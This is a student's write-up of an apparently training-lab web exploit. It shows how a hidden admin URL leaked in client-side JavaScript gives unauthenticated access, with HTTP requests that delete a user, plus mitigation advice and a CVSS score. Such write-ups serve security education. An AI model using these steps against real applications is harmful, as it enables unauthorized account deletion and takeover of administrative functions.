# Unprotected Admin Functionality with Unpredictable URL

**Name:** Siddharth R  
**Roll:** 23BCS10076  

## Description

The application contains administrative functionality that is not protected by proper access controls. Instead of enforcing authentication and authorization checks, the application relies on the assumption that the administrative URL is difficult to discover.

Although the admin panel is located at an unpredictable path, its location is disclosed within client-side resources exposed to users. An attacker can review the application's source code and identify the hidden administrative endpoint.

Once the endpoint is discovered, an attacker can access the administrative interface and perform privileged actions without authorization.

---

## Steps to Exploit

1. Navigate to the application homepage.
2. View the page source using:
   - Browser Developer Tools, or
   - Burp Suite HTTP history.
3. Review the HTML and JavaScript files loaded by the page.
4. Locate JavaScript code that references the administrative panel URL.
5. Identify the hidden administrative endpoint.

Example:

```javascript
var adminPanel = "/admin-5ggmti";
```

6. Browse directly to the disclosed administrative URL.
7. Observe that the admin interface is accessible without authentication.
8. Locate the user management functionality.
9. Delete the user account:

```text
carlos
```

10. The lab is solved successfully.

---

## Proof of Concept

![alt text](image-1.png)

### Source Code Disclosure

```html
<script>
var adminPanel = "/admin-5ggmti";
</script>
```

### Administrative Endpoint

```http
GET /admin-5ggmti HTTP/1.1
```

### Administrative Action

```http
GET /admin-5ggmti/delete?username=carlos HTTP/1.1
```

### Result

```text
Administrative panel accessed successfully.
Target user deleted successfully.
```

The application grants access to administrative functionality without verifying user privileges.

---

## Impact

- Unauthorized access to administrative functionality.
- Privilege escalation without authentication.
- Ability to modify or delete user accounts.
- Exposure of sensitive administrative operations.
- Complete compromise of application administration.
- Loss of integrity and trust in access control mechanisms.

---

## Mitigation / Remediation

1. Enforce authentication on all administrative endpoints.
2. Implement server-side authorization checks for privileged actions.
3. Never rely on hidden or unpredictable URLs for security.
4. Restrict access using role-based access control (RBAC).
5. Remove sensitive endpoint references from client-side code.
6. Conduct regular access-control reviews and penetration testing.
7. Apply the principle of least privilege.

---

## CVSS Score

**CVSS v3.1 Score: 8.8 (High)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Endpoint discovery requires only source code inspection)

**Privileges Required:** None (No authentication required)

**User Interaction:** None (No victim interaction required)

**Scope:** Unchanged (Impact remains within the application)

**Confidentiality Impact:** High (Access to sensitive administrative data)

**Integrity Impact:** High (Ability to perform privileged administrative actions)

**Availability Impact:** None (No direct service disruption observed)

---

## Conclusion

The application exposes administrative functionality without enforcing proper authorization controls. Although the administrative URL is intended to be difficult to discover, it is disclosed within client-side resources and can be easily identified. Security should never rely on obscurity alone; all administrative functionality must be protected through robust authentication and authorization mechanisms.
